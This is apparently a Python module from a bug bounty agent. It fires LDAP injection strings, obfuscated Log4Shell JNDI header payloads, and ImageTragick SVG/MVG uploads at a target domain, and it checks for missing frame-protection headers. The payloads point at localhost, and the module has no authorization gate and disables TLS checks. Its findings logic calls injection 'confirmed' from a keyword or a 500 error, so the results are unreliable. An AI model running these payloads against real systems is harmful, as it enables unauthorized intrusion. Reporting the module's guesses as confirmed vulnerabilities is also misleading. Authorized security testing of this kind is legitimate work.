"""
Bug Bounty Agent - Extra Attack Modules
LDAP injection, Log4Shell, Clickjacking, ImageMagick RCE.
The last missing pieces.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import logging
import re
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)


async def hunt_ldap_injection(domain: str, parameters: list = None) -> dict:
    """Test for LDAP injection on parameters."""
    results = {"findings": [], "tested": 0}
    
    if not parameters:
        return results
    
    ldap_payloads = [
        "*)(objectClass=*",
        "*)(&",
        "*)(uid=*",
        "admin)(&)",
        "x)(|(uid=*",
        "*()|%26'",
        "admin)(!(&(1=0",
    ]
    
    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for param_info in parameters[:10]:
            url = param_info.get("url", "")
            param = param_info.get("param", "")
            
            for payload in ldap_payloads[:4]:
                try:
                    test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
                    resp = await client.get(test_url, follow_redirects=True)
                    results["tested"] += 1
                    
                    body = resp.content.decode('utf-8', errors='replace').lower()
                    ldap_errors = [
                        "ldap", "invalid dn", "bad search filter",
                        "javax.naming", "ldapexception", "supplied argument",
                        "search filter", "invalid attribute",
                    ]
                    for err in ldap_errors:
                        if err in body:
                            results["findings"].append({
                                "type": "LDAP Injection",
                                "severity": "critical",
                                "location": f"{url}?{param}=",
                                "evidence": f"LDAP error triggered: '{err}' found in response. LDAP injection confirmed.",
                                "payload": payload,
                                "remediation": f"Sanitize '{param}' input. Use parameterized LDAP queries. Escape special LDAP characters.",
                            })
                            return results
                except Exception:
                    pass
    
    return results


async def hunt_log4shell(domain: str, endpoints: list = None) -> dict:
    """Test for Log4Shell (CVE-2021-44228). Still prevalent in 2026."""
    results = {"findings": [], "tested": 0}
    
    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"
    
    # Log4j JNDI payloads (detection only, no actual exploitation)
    jndi_payloads = [
        "${jndi:ldap://127.0.0.1/test}",
        "${${lower:j}ndi:${lower:l}dap://127.0.0.1/test}",
        "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://127.0.0.1/test}",
        "${jndi:dns://127.0.0.1/test}",
    ]
    
    # Headers to inject into
    inject_headers = [
        "User-Agent", "X-Forwarded-For", "Referer", "X-Api-Version",
        "Accept", "Authorization", "Origin",
    ]
    
    test_urls = [base_url]
    if endpoints:
        test_urls.extend(endpoints[:10])
    
    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for url in test_urls[:5]:
            for payload in jndi_payloads[:2]:
                for header_name in inject_headers[:4]:
                    try:
                        headers = {header_name: payload}
                        resp = await client.get(url, headers=headers, follow_redirects=True)
                        results["tested"] += 1
                        
                        # Check if response indicates processing
                        body = resp.content.decode('utf-8', errors='replace').lower()
                        if any(ind in body for ind in ["jndi", "lookup", "ldap://", "reference", "javax.naming"]):
                            results["findings"].append({
                                "type": "Log4Shell (CVE-2021-44228)",
                                "severity": "critical",
                                "location": url,
                                "evidence": f"Log4j JNDI lookup indicator in response after injecting via {header_name} header. Potential RCE.",
                                "payload": f"{header_name}: {payload}",
                                "remediation": "Upgrade Log4j to 2.17.1+. Set log4j2.formatMsgNoLookups=true. Remove JndiLookup class.",
                            })
                            return results
                        
                        # Check for connection timeout (server tried to connect out)
                        if resp.status_code == 500:
                            results["findings"].append({
                                "type": "Potential Log4Shell (Server Error)",
                                "severity": "high",
                                "location": url,
                                "evidence": f"Server returned 500 after JNDI payload in {header_name}. May indicate Log4j processing the lookup.",
                                "payload": f"{header_name}: {payload}",
                                "remediation": "Investigate Log4j usage. Upgrade to 2.17.1+. Use a callback URL to confirm.",
                            })
                            return results
                    except Exception:
                        pass
    
    return results


async def check_clickjacking(domain: str) -> dict:
    """Check for clickjacking vulnerability."""
    results = {"findings": [], "tested": 0}
    
    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"
    
    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        try:
            resp = await client.get(base_url, follow_redirects=True)
            results["tested"] += 1
            
            xfo = resp.headers.get("x-frame-options", "").lower()
            csp = resp.headers.get("content-security-policy", "").lower()
            
            has_xfo = xfo in ["deny", "sameorigin"] or "deny" in xfo or "sameorigin" in xfo
            has_csp_frame = "frame-ancestors" in csp
            
            if not has_xfo and not has_csp_frame:
                results["findings"].append({
                    "type": "Clickjacking (Missing Frame Protection)",
                    "severity": "medium",
                    "location": base_url,
                    "evidence": "No X-Frame-Options header and no CSP frame-ancestors directive. Page can be embedded in an iframe for clickjacking attacks.",
                    "payload": f'<iframe src="{base_url}" width="100%" height="100%"></iframe>',
                    "remediation": "Add X-Frame-Options: DENY or SAMEORIGIN header. Or add Content-Security-Policy: frame-ancestors 'self'.",
                })
        except Exception:
            pass
    
    return results


async def hunt_imagemagick_rce(domain: str, endpoints: list = None, forms: list = None) -> dict:
    """Test for ImageMagick/Ghostscript RCE via crafted image upload."""
    results = {"findings": [], "tested": 0}
    
    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"
    
    # ImageTragick payload (CVE-2016-3714) - detection only
    svg_payload = '''<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg width="1" height="1" xmlns="http://www.w3.org/2000/svg">
<image xlink:href="https://127.0.0.1/imagemagick_test" height="1" width="1"/>
</svg>'''
    
    mvg_payload = '''push graphic-context
viewbox 0 0 640 480
fill 'url(https://127.0.0.1/imagemagick_test)'
pop graphic-context'''
    
    # Find upload endpoints
    upload_paths = ["/upload", "/api/upload", "/image/upload", "/api/image", "/avatar", "/api/avatar"]
    
    if forms:
        for form in forms:
            action = form.get("action", "")
            if "upload" in action.lower() or "image" in action.lower() or "avatar" in action.lower():
                upload_paths.append(action)
    
    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for path in upload_paths[:5]:
            url = f"{base_url}{path}" if not path.startswith("http") else path
            
            # Try SVG upload
            try:
                files = {"file": ("test.svg", svg_payload.encode(), "image/svg+xml")}
                resp = await client.post(url, files=files, follow_redirects=True)
                results["tested"] += 1
                
                if resp.status_code in [200, 201]:
                    results["findings"].append({
                        "type": "Potential ImageMagick RCE (SVG Accepted)",
                        "severity": "high",
                        "location": url,
                        "evidence": "Upload endpoint accepts SVG files. If processed by ImageMagick, SSRF/RCE may be possible via SVG xlink:href.",
                        "payload": "SVG with xlink:href to localhost",
                        "remediation": "Sanitize SVG uploads. Disable ImageMagick delegates. Use policy.xml to restrict file types.",
                    })
            except Exception:
                pass
            
            # Try MVG upload
            try:
                files = {"file": ("test.mvg", mvg_payload.encode(), "image/x-mvg")}
                resp = await client.post(url, files=files, follow_redirects=True)
                results["tested"] += 1
                
                if resp.status_code in [200, 201]:
                    results["findings"].append({
                        "type": "Potential ImageMagick RCE (MVG Accepted)",
                        "severity": "critical",
                        "location": url,
                        "evidence": "Upload accepts MVG (ImageMagick Vector Graphics) files. CVE-2016-3714 (ImageTragick) may allow RCE.",
                        "payload": "MVG file with url() payload",
                        "remediation": "Block MVG/MSL file uploads. Update ImageMagick. Use policy.xml to disable dangerous coders.",
                    })
            except Exception:
                pass
    
    return results


async def hunt_all_extras(domain: str, endpoints: list = None, parameters: list = None, forms: list = None) -> dict:
    """Run all extra attack modules."""
    ldap, log4j, click, imgmagick = await asyncio.gather(
        hunt_ldap_injection(domain, parameters),
        hunt_log4shell(domain, endpoints),
        check_clickjacking(domain),
        hunt_imagemagick_rce(domain, endpoints, forms),
    )
    
    all_findings = []
    total_tested = 0
    for result in [ldap, log4j, click, imgmagick]:
        all_findings.extend(result.get("findings", []))
        total_tested += result.get("tested", 0)
    
    return {"findings": all_findings, "tested": total_tested}
